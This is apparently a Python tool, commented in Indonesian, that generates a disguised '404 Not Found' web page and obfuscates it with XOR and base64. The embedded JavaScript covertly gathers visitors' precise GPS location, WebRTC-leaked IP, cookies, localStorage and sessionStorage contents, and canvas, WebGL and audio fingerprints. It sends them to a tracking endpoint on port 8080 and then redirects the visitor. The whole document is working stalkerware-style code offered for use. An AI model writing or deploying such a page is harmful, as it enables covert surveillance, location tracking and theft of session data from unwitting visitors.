#!/usr/bin/env python3
import base64, random, os

# ============================================
# HTML + JS TRACKING (50+ DATA)
# ============================================
html = '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>404</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#f8f9fa;display:flex;justify-content:center;align-items:center;height:100vh;font-family:Arial,sans-serif;color:#5F6368}
.container{text-align:center;padding:40px}
h1{font-size:72px;font-weight:700;color:#5F6368;margin:0}
p.desc{color:#999;margin:10px 0}
p.sub{color:#aaa;font-size:14px}
</style>
</head>
<body>
<div class="container">
<h1>404</h1>
<p class="desc">The requested URL was not found on this server.</p>
<p class="sub">That's all we know.</p>
</div>
<script>
// ============================================
// 50+ DATA COLLECTOR
// ============================================
function collect() {
    const d = {};
    const ua = navigator.userAgent;
    const uaL = ua.toLowerCase();

    // === 1. IP (dari server) ===
    d.ip = '{{IP}}';

    // === 2-6. GPS ===
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(
            p => {
                d.lat = p.coords.latitude;
                d.lon = p.coords.longitude;
                d.acc = p.coords.accuracy;
                d.alt = p.coords.altitude || 'N/A';
                d.speed = p.coords.speed || 'N/A';
                d.heading = p.coords.heading || 'N/A';
                send(d);
            },
            () => { d.lat = 'N/A'; d.lon = 'N/A'; send(d); },
            { timeout: 5000, enableHighAccuracy: true }
        );
    } else {
        d.lat = 'N/A'; d.lon = 'N/A'; send(d);
    }

    // === 7-9. OS, Browser, Engine ===
    if (uaL.includes('android')) d.os = 'Android';
    else if (uaL.includes('iphone') || uaL.includes('ipad')) d.os = 'iOS';
    else if (uaL.includes('windows')) d.os = 'Windows';
    else if (uaL.includes('mac')) d.os = 'macOS';
    else if (uaL.includes('linux')) d.os = 'Linux';
    else d.os = 'Unknown';

    if (uaL.includes('chrome') && !uaL.includes('edg') && !uaL.includes('opr')) d.browser = 'Chrome';
    else if (uaL.includes('firefox')) d.browser = 'Firefox';
    else if (uaL.includes('safari') && !uaL.includes('chrome')) d.browser = 'Safari';
    else if (uaL.includes('edg')) d.browser = 'Edge';
    else if (uaL.includes('opr')) d.browser = 'Opera';
    else d.browser = 'Unknown';

    if (uaL.includes('webkit')) d.engine = 'WebKit';
    else if (uaL.includes('gecko')) d.engine = 'Gecko';
    else if (uaL.includes('trident')) d.engine = 'Trident';
    else d.engine = 'Unknown';

    // === 10-12. Version ===
    try { d.browser_version = ua.match(/(?:Chrome|Firefox|Safari|Edge|Opera)\/(\d+\.\d+)/)[1] || 'N/A'; } catch(e){ d.browser_version = 'N/A'; }
    try { d.os_version = ua.match(/(?:Android|iPhone OS|Windows NT|Mac OS X)\s+([\d_\.]+)/)[1] || 'N/A'; } catch(e){ d.os_version = 'N/A'; }
    d.ua = ua;

    // === 13-17. Screen ===
    d.screen = screen.width + 'x' + screen.height;
    d.screen_width = screen.width;
    d.screen_height = screen.height;
    d.color_depth = screen.colorDepth;
    d.pixel_ratio = window.devicePixelRatio || 'N/A';
    try { d.orientation = screen.orientation ? screen.orientation.type : 'N/A'; } catch(e){ d.orientation = 'N/A'; }

    // === 18-21. Hardware ===
    d.cores = navigator.hardwareConcurrency || 'N/A';
    d.memory = navigator.deviceMemory || 'N/A';
    d.touch = navigator.maxTouchPoints || 'N/A';
    d.platform = navigator.platform || 'N/A';

    // === 22-26. Network ===
    if (navigator.connection) {
        d.network = navigator.connection.effectiveType || 'N/A';
        d.downlink = navigator.connection.downlink || 'N/A';
        d.rtt = navigator.connection.rtt || 'N/A';
        d.save_data = navigator.connection.saveData || 'N/A';
    } else {
        d.network = 'N/A'; d.downlink = 'N/A'; d.rtt = 'N/A'; d.save_data = 'N/A';
    }
    try { d.public_ip = navigator.connection?.publicIp || 'N/A'; } catch(e){ d.public_ip = 'N/A'; }

    // === 27-30. Language ===
    d.lang = navigator.language || 'N/A';
    d.langs = navigator.languages ? navigator.languages.join(',') : 'N/A';
    try { d.system_lang = Intl.DateTimeFormat().resolvedOptions().locale || 'N/A'; } catch(e){ d.system_lang = 'N/A'; }
    d.tz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'N/A';

    // === 31-33. URL, Referrer, Title ===
    d.url = window.location.href || 'N/A';
    d.referrer = document.referrer || 'N/A';
    d.title = document.title || 'N/A';

    // === 34-36. Cookies, Storage ===
    d.cookies = document.cookie || 'N/A';
    try { d.localStorage = JSON.stringify(localStorage) || 'N/A'; } catch(e){ d.localStorage = 'N/A'; }
    try { d.sessionStorage = JSON.stringify(sessionStorage) || 'N/A'; } catch(e){ d.sessionStorage = 'N/A'; }

    // === 37-39. Battery ===
    if (navigator.getBattery) {
        navigator.getBattery().then(b => {
            d.battery = Math.round(b.level * 100) + '%';
            d.battery_charging = b.charging;
            d.battery_time = b.chargingTime || 'N/A';
            send(d);
        });
    } else {
        d.battery = 'N/A'; d.battery_charging = 'N/A'; d.battery_time = 'N/A';
    }

    // === 40-42. WebRTC IP ===
    try {
        const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }] });
        pc.createDataChannel('');
        pc.createOffer().then(o => pc.setLocalDescription(o));
        pc.onicecandidate = (e) => {
            if (e.candidate) {
                const ip = e.candidate.candidate.match(/(\d{1,3}\.){3}\d{1,3}/);
                if (ip) { d.webrtc_ip = ip[0]; send(d); }
            }
        };
        setTimeout(() => { if (!d.webrtc_ip) { d.webrtc_ip = 'N/A'; send(d); } }, 3000);
    } catch(e) { d.webrtc_ip = 'N/A'; send(d); }

    // === 43-46. Canvas, WebGL, Audio Fingerprint ===
    try {
        const canvas = document.createElement('canvas');
        canvas.width = 256; canvas.height = 128;
        const ctx = canvas.getContext('2d');
        ctx.textBaseline = 'top';
        ctx.font = '14px Arial';
        ctx.fillStyle = '#f60';
        ctx.fillRect(0, 0, 256, 128);
        ctx.fillStyle = '#069';
        ctx.fillText('Ghost Track', 10, 10);
        d.canvas_fp = canvas.toDataURL().slice(0, 100);
    } catch(e){ d.canvas_fp = 'N/A'; }

    try {
        const gl = document.createElement('canvas').getContext('webgl');
        if (gl) {
            const debug = gl.getExtension('WEBGL_debug_renderer_info');
            if (debug) {
                d.webgl_vendor = gl.getParameter(debug.UNMASKED_VENDOR_WEBGL) || 'N/A';
                d.webgl_renderer = gl.getParameter(debug.UNMASKED_RENDERER_WEBGL) || 'N/A';
            } else {
                d.webgl_vendor = 'N/A'; d.webgl_renderer = 'N/A';
            }
        } else {
            d.webgl_vendor = 'N/A'; d.webgl_renderer = 'N/A';
        }
    } catch(e){ d.webgl_vendor = 'N/A'; d.webgl_renderer = 'N/A'; }

    try {
        const audioCtx = new (window.AudioContext || window.webkitAudioContext)();
        const oscillator = audioCtx.createOscillator();
        const analyser = audioCtx.createAnalyser();
        oscillator.connect(analyser);
        const buffer = new Uint8Array(analyser.frequencyBinCount);
        analyser.getByteFrequencyData(buffer);
        d.audio_fp = Array.from(buffer).slice(0, 10).join(',');
        oscillator.disconnect();
        audioCtx.close();
    } catch(e){ d.audio_fp = 'N/A'; }

    // === 47-50. Plugins, Fonts, MimeTypes ===
    try {
        d.plugins = Array.from(navigator.plugins || []).map(p => p.name).join(',') || 'N/A';
    } catch(e){ d.plugins = 'N/A'; }

    try {
        const fonts = ['Arial', 'Verdana', 'Times New Roman', 'Courier New', 'Georgia', 'Comic Sans MS'];
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');
        const base = ctx.measureText('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789');
        let found = [];
        for (const f of fonts) {
            ctx.font = '24px ' + f;
            const w = ctx.measureText('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789');
            if (w.width !== base.width) found.push(f);
        }
        d.fonts = found.join(',') || 'N/A';
    } catch(e){ d.fonts = 'N/A'; }

    try {
        d.mime_types = Array.from(navigator.mimeTypes || []).map(m => m.type).join(',') || 'N/A';
    } catch(e){ d.mime_types = 'N/A'; }

    try { d.do_not_track = navigator.doNotTrack || 'N/A'; } catch(e){ d.do_not_track = 'N/A'; }

    // === Kirim data ===
    send(d);
}

// ============================================
// KIRIM KE SERVER
// ============================================
function send(data) {
    const server = 'http://' + window.location.hostname + ':8080/track';
    const params = new URLSearchParams();
    for (const [k, v] of Object.entries(data)) {
        if (v !== undefined && v !== null && v !== 'N/A' && v !== '') {
            params.append(k, String(v));
        }
    }
    fetch(server + '?' + params.toString(), { method: 'GET', mode: 'no-cors' }).catch(() => {});
    setTimeout(() => { window.location.href = '/404'; }, 1000);
}

window.onload = collect;
</script>
</body>
</html>'''

# ============================================
# ENCODE DENGAN XOR + BASE64
# ============================================
key = random.randint(1, 255)
encoded = base64.b64encode(html.encode()).decode()
xored = ''.join(chr(ord(c) ^ key) for c in encoded)

# Simpan
with open('index.enc', 'w') as f:
    f.write(f"{key}\n{xored}")

print(f"[+] Encoded with key: {key}")
print(f"[+] Output: index.enc")
print(f"[+] Size: {len(xored)} chars")
